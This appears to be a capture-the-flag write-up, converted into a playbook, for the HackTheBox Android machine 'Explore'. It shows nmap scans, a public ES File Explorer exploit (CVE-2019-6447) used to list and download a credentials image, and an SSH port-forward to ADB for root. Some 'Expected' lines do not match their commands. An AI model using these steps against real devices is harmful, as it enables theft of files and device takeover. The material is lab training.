# Explore - Android (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B7C399721961F778`
> Repository: darth-web/HackTheBox
> Original path: Explore/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Explore/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This is an Android box on HackTheBox (HTB). It is currently marked as 'Easy' and aims to exploit a vulnerability in ES File Explorer. This allowed access to files off a mobile and subsequent access to files/photos, one allowing me to grab a password scribbled on a note, saved as an image. I acted on this by SSH'ing as the user and thereby access the Android Debug (ADB) service, which allowed me to escalate permissions to gain root level access.

## Concept

This is an Android box on HackTheBox (HTB). It is currently marked as 'Easy' and aims to exploit a vulnerability in ES File Explorer. This allowed access to files off a mobile and subsequent access to files/photos, one allowing me to grab a password scribbled on a note, saved as an image. I acted on this by SSH'ing as the user and thereby access the Android Debug (ADB) service, which allowed me to escalate permissions to gain root level access.

## Objective

Reproduce the documented solution for Explore - Android (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap Scan(s)
- Exploring ADB as an option - will be coming back to ADB
- Exploring ADB as an option - will be coming back to ADB (command 2)
- PrivEsc to gain root

## Tools

nmap, python, file

## Phases

### recon: Nmap Scan(s)

Perform the documented Nmap Scan(s) step.

```bash
Nmap -sV Scan

nmap -sV {target_ip} -vv
Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-21 03:07 EDT

Not shown: 998 closed ports
Reason: 998 conn-refused
PORT     STATE    SERVICE REASON      VERSION
2222/tcp open     ssh     syn-ack     (protocol 2.0)
5555/tcp filtered freeciv no-response
1 service unrecognized despite returning data

Scanning All Ports

nmap -p- {target_ip} -vv
Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-21 03:27 EDT
Initiating Ping Scan at 03:27
Scanning {target_ip} [2 ports]

Scanned at 2021-10-21 03:27:07 EDT for 50s
Not shown: 65530 closed ports
Reason: 65530 conn-refused
PORT      STATE    SERVICE      REASON
2222/tcp  open     EtherNetIP-1 syn-ack - SSH
5555/tcp  filtered freeciv      no-response - ADB. Android Debug Bridge
36135/tcp open     unknown      syn-ack
42135/tcp open     unknown      syn-ack
59777/tcp open     unknown      syn-ack - ES File Explorer
```

### analysis: Exploring ADB as an option - will be coming back to ADB

ES File Explorer {target_ip}.4 - Arbitrary File Read I ran the following Python script to list

```bash
python3 50070.py listPics {target_ip} - list images present

==================================================================
|    ES File Explorer Open Port Vulnerability : CVE-2019-6447    |
|                Coded By : Nehal a.k.a PwnerSec                 |
==================================================================

name : concept.jpg
time : 4/21/21 02:38:08 AM
location : /storage/emulated/0/DCIM/concept.jpg
size : 135.33 KB (138,573 Bytes)

name : anc.png
time : 4/21/21 02:37:50 AM
location : /storage/emulated/0/DCIM/anc.png
size : 6.24 KB (6,392 Bytes)

name : creds.jpg - **seemed interesting**
time : 4/21/21 02:38:18 AM
location : /storage/emulated/0/DCIM/creds.jpg
size : 1.14 MB (1,200,401 Bytes)

name : 224_anc.png
time : 4/21/21 02:37:21 AM
location : /storage/emulated/0/DCIM/224_anc.png
size : 124.88 KB (127,876 Bytes)
```

**Expected:** Android Debug Bridge version 1.0.41
Version 28.0.2-debian
Installed as /usr/lib/android-sdk/platform-tools/ad

### analysis: Exploring ADB as an option - will be coming back to ADB (command 2)

ES File Explorer {target_ip}.4 - Arbitrary File Read I ran the following Python script to list

```bash
python3 50070.py getFile {target_ip} /storage/emulated/0/DCIM/creds.jpg - download file to local machine

==================================================================
|    ES File Explorer Open Port Vulnerability : CVE-2019-6447    |
|                Coded By : Nehal a.k.a PwnerSec                 |
==================================================================

[+] Downloading file...
[+] Done. Saved as `out.dat`.
```

**Expected:** Android Debug Bridge version 1.0.41
Version 28.0.2-debian
Installed as /usr/lib/android-sdk/platform-tools/ad

### privilege_escalation: PrivEsc to gain root

I re-ran SSH on Kristi's account on port 2222 to set up port forwarding This allows me to connect to ADB, which offers a shell which can be leveraged to in turn, get the root.txt flag in the /data directory

```bash
ssh kristi@{target_ip} -p 2222 -L 5555:localhost:5555
```

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Explore/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Explore/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
